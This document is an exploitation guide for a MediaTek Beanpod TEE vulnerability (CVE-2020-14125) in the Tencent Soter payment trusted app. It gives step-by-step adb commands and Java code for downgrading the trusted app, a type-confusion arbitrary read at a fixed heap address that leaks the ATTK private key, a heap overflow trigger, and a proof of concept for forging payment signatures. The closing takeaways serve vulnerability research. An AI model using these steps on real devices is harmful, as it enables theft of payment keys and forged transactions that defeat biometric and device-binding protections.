# TEE Trusted App Downgrade and Arbitrary Read for Payment Key Extraction

CVE: CVE-2020-14125

## Overview

TEE applications on MediaTek Beanpod TEE are vulnerable to three-stage attack chain: trusted app downgrade (missing version fields in `.ta` file format), heap overflow in command handlers, and arbitrary memory read via missing `TEEC_Operation` parameter type checking. When payment framework trusted app (e.g., Tencent Soter) is reachable from unprivileged Android code via unprotected system service proxy, attacker can extract RSA private keys (ATTK/ASK/AuthKey) used to sign payment transactions, fully compromising payment integrity.

## Indicators of Vulnerability

- Device uses MediaTek chip with Beanpod TEE; stores trusted apps as `.ta` files under `/vendor/thh/ta/` using UUID filenames (e.g. `d78d338b1ac349e09f65f4efe179739d.ta`)
- `.ta` file format has no version control field — TEE loads any validly-signed `.ta` regardless of version
- System app exports service (e.g. `SoterService`) proxying `TEEC_InvokeCommand` to payment trusted app with no Android permission protecting service binding
- No ASLR within trusted app memory space — heap layout is deterministic
- Payment trusted app's `EXPORT_ASK_KEY` handler (command `0x1005`) loads ATTK private key into heap then frees without zeroing — key remains at predictable address
- Older trusted app versions do not validate `TEEC_Operation` parameter types: `TEEC_VALUE` (integer) passed where `TEEC_MEMREF` (buffer pointer) expected causes integer to be treated as virtual address → arbitrary read

## Exploitation Methodology

1. **Enumerate trusted apps on target device**

   ```bash
   # List trusted apps installed under the TEE vendor partition
   ls /vendor/thh/ta/
   # soter payment trusted app — UUID filename:
   #   d78d338b1ac349e09f65f4efe179739d.ta
   # thhadmin trusted app:
   #   0102030405060708090a0b0c0d0e0f10.ta

   # Pull the current .ta binary for analysis
   adb pull /vendor/thh/ta/d78d338b1ac349e09f65f4efe179739d.ta ./soter_current.ta
   ```

2. **Obtain vulnerable older firmware image** and extract older `.ta` binary where `soter` trusted app lacks `TEEC_Operation` type checking. `.ta` carries valid vendor signature, so TEE accepts it.

3. **Downgrade trusted app** by replacing current `.ta` on device with older version:

   ```bash
   # Push the older (vulnerable) trusted app — TEE accepts it because the signature is valid
   # and the file format has no version field to reject downgrades
   adb push soter_vulnerable.ta /vendor/thh/ta/d78d338b1ac349e09f65f4efe179739d.ta
   ```

4. **Verify unprotected service proxy is accessible** from unprivileged application:

   ```java
   // Attempt to bind SoterService from a zero-permission test APK.
   // Successful binding confirms the proxy path is open to all apps.
   Intent intent = new Intent();
   intent.setComponent(new ComponentName(
       "com.tencent.soter.soterserver",  // system app acting as TEE proxy
       "com.tencent.soter.soterserver.SoterService"
   ));
   context.bindService(intent, serviceConnection, Context.BIND_AUTO_CREATE);
   ```

5. **Trigger ATTK private key loading into heap memory** by sending `EXPORT_ASK_KEY` command (`0x1005`) via `TEEC_InvokeCommand`. Trusted app loads ATTK RSA private key, then frees allocation without zeroing:

   ```java
   // Command 0x1005 = EXPORT_ASK_KEY
   // After this call returns, ATTK key bytes remain at a known heap offset
   // (no ASLR — address is deterministic: 0x38c140 in tested firmware)
   invokeTeecCommand(0x1005, prepareExportAskParams());
   ```

6. **Read freed key material using arbitrary read primitive.** `HAS_AUTH_KEY` command (`0x100b`) expects buffer reference in second `TEEC_Operation` parameter. In vulnerable `.ta`, passing `TEEC_VALUE` integer instead causes integer to be treated as memory address:

   ```java
   // Exploit the missing type-check: pass target address as a TEEC_VALUE
   // instead of a TEEC_MEMREF. The TA reads from 0x38c140 and returns its content.
   TEEC_Operation op = new TEEC_Operation();
   op.params[1] = new TEEC_Value(0x38c140, 0);  // address of freed ATTK key buffer
   op.paramTypes = TEEC_PARAM_TYPES(
       TEEC_NONE,
       TEEC_VALUE_INPUT,  // type mismatch — TA expects MEMREF, gets VALUE → arbitrary read
       TEEC_NONE,
       TEEC_NONE
   );
   byte[] leakedKey = invokeTeecCommand(0x100b, op);  // HAS_AUTH_KEY command
   ```

 Alternatively, use `GENERATE_AUTH_KEY` (`0x1008`) combined with `HAS_AUTH_KEY` to trigger read path without generating log output.

7. **Verify extracted key material.** RSA private key returned is in MatrixSSL raw format (not PEM): contains private exponent `d` and modulus `N` directly:

   ```python
   # The extracted blob is a MatrixSSL-format RSA key: raw (d, N) integers
   # Not PEM-encoded — use MatrixSSL or manually reconstruct the RSA key structure
   from Crypto.PublicKey import RSA
   # Parse raw (d, N) from the leaked buffer and construct an RSA key object
   # for verification. Exact offsets depend on the trusted app version.
   ```

8. **Test heap overflow in `initSigh` handler (command `0x100C`)** independently. Supplying AuthKey alias and challenge whose concatenated length exceeds `0x198` bytes overwrites heap memory after session buffer — usable for arbitrary code execution within trusted app:

   ```java
   // initSigh = command 0x100C
   // Buffer limit: 0x198 bytes for alias + challenge combined
   String oversizedAlias = "A".repeat(0x100);
   byte[] oversizedChallenge = new byte[0x200];  // total > 0x198 → overflow
   invokeInitSigh(0x100C, oversizedAlias, oversizedChallenge);
   ```

## Example Requests and Responses

### TEEC_InvokeCommand call structure (Java via SoterService proxy)

```java
// TEEC_InvokeCommand is the standard GlobalPlatform TEE Client API entry point.
// commandID selects the handler within the trusted app.
// operation carries typed input/output parameters (up to 4 slots).

public byte[] invokeTeecCommand(int commandID, TEEC_Operation operation) {
    // SoterService forwards this call into the kernel TEE driver,
    // which context-switches to the secure world and runs the trusted app handler.
    return soterServiceBinder.invokeCommand(commandID, operation);
}
```

### Arbitrary read primitive — detailed parameter layout

```java
// GlobalPlatform parameter type encoding:
//   TEEC_NONE         = 0x0  — slot unused
//   TEEC_VALUE_INPUT  = 0x6  — 32-bit integer pair, passed by value
//   TEEC_MEMREF_*     = 0x1/0x2/0x3/0x5 — buffer pointer + size
//
// Vulnerability: the TA checks only that a parameter is present,
// not whether its type matches the expected MEMREF type.
// Passing TEEC_VALUE where MEMREF is expected → integer treated as pointer.

TEEC_Operation op = buildOperation(
    TEEC_NONE,          // param[0]: unused
    TEEC_VALUE_INPUT,   // param[1]: ← should be TEEC_MEMREF; type mismatch triggers arb-read
    TEEC_NONE,          // param[2]: unused
    TEEC_NONE           // param[3]: unused
);
op.params[1].value.a = 0x38c140;  // target address (freed ATTK key; fixed due to no ASLR)
op.params[1].value.b = 0;

// Expected normal response: boolean indicating key existence
// Actual response (vulnerable version): bytes from address 0x38c140
byte[] response = invokeTeecCommand(0x100b /* HAS_AUTH_KEY */, op);
```

### Trusted app file path and UUID filename convention

```bash
# Beanpod TEE trusted apps live at:
#   /vendor/thh/ta/<UUID>.ta
#
# UUID is the trusted app's identity — TEE uses it to route TEEC_OpenSession calls.
# .ta file is signed by vendor; TEE verifies signature
# but (in vulnerable firmware) does NOT check a version field,
# because the file format does not contain one.
#
# Downgrade: replace current .ta with older signed .ta of the same UUID.
# The TEE loads it without complaint.
ls /vendor/thh/ta/
# d78d338b1ac349e09f65f4efe179739d.ta  ← soter payment trusted app
# 0102030405060708090a0b0c0d0e0f10.ta  ← thhadmin trusted app
```

## Validation and Impact Demonstration

**CONFIRM** — Establish downgrade path is open and SoterService accessible:

```bash
# 1. Confirm no version field in .ta format by diffing old and new .ta headers
#    If the TEE accepts the older .ta after push → downgrade confirmed.
adb push soter_vulnerable.ta /vendor/thh/ta/d78d338b1ac349e09f65f4efe179739d.ta

# 2. Confirm SoterService is bindable from a zero-permission APK
#    (successful bind = unprotected proxy path confirmed)
```

**EXPLOIT** — Execute three-stage chain to extract key material:

```java
// Stage 1: downgrade (done via adb above)

// Stage 2: load ATTK key into heap
invokeTeecCommand(0x1005 /* EXPORT_ASK_KEY */, prepareExportAskParams());
// Key is now freed but resident at 0x38c140 (no ASLR → deterministic)

// Stage 3: arbitrary read via type-confusion on HAS_AUTH_KEY (0x100b)
byte[] attk = invokeTeecCommand(0x100b, buildArbReadOp(0x38c140));
// attk[] now contains raw RSA (d, N) — the ATTK private key
```

**POC** — Demonstrate signing authority with extracted key:

```python
# Parse the raw MatrixSSL RSA key blob (non-PEM: direct d and N integers)
# and produce a valid payment-framework signature over a test challenge.
# A valid signature from the extracted key proves full key compromise —
# an attacker can sign arbitrary authentication assertions, bypassing
# biometric/device-binding verification in any app that trusts this key.

# Impact this vulnerability class enables:
# - Sign arbitrary payment or authentication assertions on behalf of the device
# - Forge per-app AuthKey certificates (since ATTK signs ASK, ASK signs AuthKey)
# - Compromise the entire key hierarchy for all apps relying on the payment TEE framework
# - Attack is stealthy: signing happens in the attacker's process, not on the victim device
```

## Key Takeaways

- TEE trusted app file formats may lack version fields; TEE loaders validate only cryptographic signature — not freshness. Makes downgrade to any historically-signed version trivially possible, reintroducing patched vulnerabilities at will.
- Identify system services proxying `TEEC_InvokeCommand` to payment/auth trusted app without requiring Android permission for binding — these are unprivileged ingress points. Enumerate `/vendor/thh/ta/` for `.ta` files and cross-reference with historical firmware images.
- **Type confusion in `TEEC_Operation` parameters is recurring pattern:** Trusted apps processing multiple command IDs through shared dispatch often forget per-command parameter type validation. Passing `TEEC_VALUE` where `TEEC_MEMREF` expected is classic form; always fuzz parameter type fields when black-box testing TEE interfaces.
- **No ASLR in TEE trusted apps significantly reduces exploit difficulty:** Heap addresses are deterministic; arbitrary read primitives immediately yield usable key material without separate leak step.
- **Realistic severity: P1.** Full private key extraction from TEE payment framework enables signing arbitrary auth or payment assertions, defeating all device-binding and biometric protections depending on compromised key hierarchy (ATTK → ASK → AuthKey).
- Generalizes to any TEE where: (a) `.ta` format lacks monotonic version counter enforced by TEE loader, (b) command handlers share dispatch loop without per-command type enforcement on `TEEC_Operation` slots, and (c) system service proxies TEE calls without Android permission gating.
